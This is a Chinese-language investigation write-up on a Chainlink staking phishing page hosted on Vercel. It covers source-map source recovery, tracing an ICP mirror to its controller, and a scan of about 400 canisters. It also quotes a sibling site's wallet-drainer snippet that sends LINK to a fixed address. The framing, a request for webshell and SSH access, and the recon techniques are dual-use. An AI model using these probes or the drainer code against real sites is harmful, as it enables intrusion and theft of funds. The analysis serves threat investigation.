# 案例：Vercel 死模板 → ICP 镜像 → 托管工厂（2026-11）

## 起点

目标 `https://chainlink-stake.vercel.app/`，要求 webshell/SSH/源码/内网。

定性（全部有证据）：

- 任意路径（`/admin` `/.env` `/api/v1` `/vercel.json`）返回**同一份 2131 字节 index.html**，POST/PUT 全部 `405` ⇒ 纯静态 CRA，无后端、无上传、无认证。
- `GET /static/js/main.8df4fc9c.chunk.js.map` → 200；`json.load()["sourcesContent"]` 解出 **9 个源文件**（App.js / Main.js / Navbar.js / index.js / serviceWorker.js + 4 图）。
- 源码里只有 `window.ethereum` / `approve()` / `stakeTokens()`，零 `fetch`/`axios`/`WebSocket`、无助记词输入 ⇒ 不是活体钓页。
- 合约 `chainId 42`（Kovan，已停测试网）；主网 `eth_getCode` 对 `0xdb26cb…`、`0x5c26b3…` 均回 `0x` ⇒ **死模板**。

结论：服务器侧零攻击面，价值全在源码泄露 + 同族/镜像关系。

## 镜像发现链

1. `urlscan.io` 查 `page.domain:chainlink-stake.vercel.app` → 结果 UUID `01a1be9a-76a6-718e-a642-856dc28399af`。
2. 从截图/页面关联到 ICP 镜像 `wal5y-lyaaa-aaaad-qfelq-cai.icp0.io`，其 `main.d0298a53.chunk.js.map` 与 Vercel 侧同 build。
3. `https://ic-api.internetcomputer.org/api/v3/canisters/wal5y-lyaaa-aaaad-qfelq-cai` → controller = `owdog-wiaaa-aaaad-qaaaq-cai`。

## 枚举结果

- 以 base index 为中心 ±400 窗口扫 canister，约 400 个响应中 **387 个归 `owdog` 控制**。
- 样本首页标题跨度：博客、银行、小游戏、静态克隆页 —— 主题无关 ⇒ **建站托管工厂**，非单一钓鱼团伙。
- 结论写进报告时明确：工厂本身 + 命中样本分布，不把 387 个第三方用户站点当同案资产。

## 真正的活体证据在兄弟域

- `chainlinkstaking.vercel.app/stake/stake.js`：
  - `const LINK_ADDRESS = "0x514910771AF9Ca656af840dff83E8264EcF986CA"`
  - `const DESTINATION_ADDRESS = "0xF8fbe54E58d6Ce9D6C35C51089c4A8D7edA5515a"`
  - `await linkContract.transfer(DESTINATION_ADDRESS, parseUnits(amount, 18))`
- 链上核：该地址 LINK 余额 0、ETH 0.00000237、7 笔交易全部是与 `0x57f3483d…` 的粉尘互转，实收 ~0.2 LINK ⇒ 「活体但未成规模」。

## 可复用判据

- 静态站「有没有后端」用**字节数一致 + 405** 证死，别靠感觉。
- CRA 生产构建经常连 `.map` 一起发布：先试 `main.<hash>.chunk.js.map`，再读 `asset-manifest.json`。
- 主网 `eth_getCode == 0x` + 源码 `chainId 42` ⇒ 合约不存在，页面是 2020 教程模板。
- 镜像 ≠ 同伙：同 build hash 只证明同一份前端，归属要看控制器与收款地址。
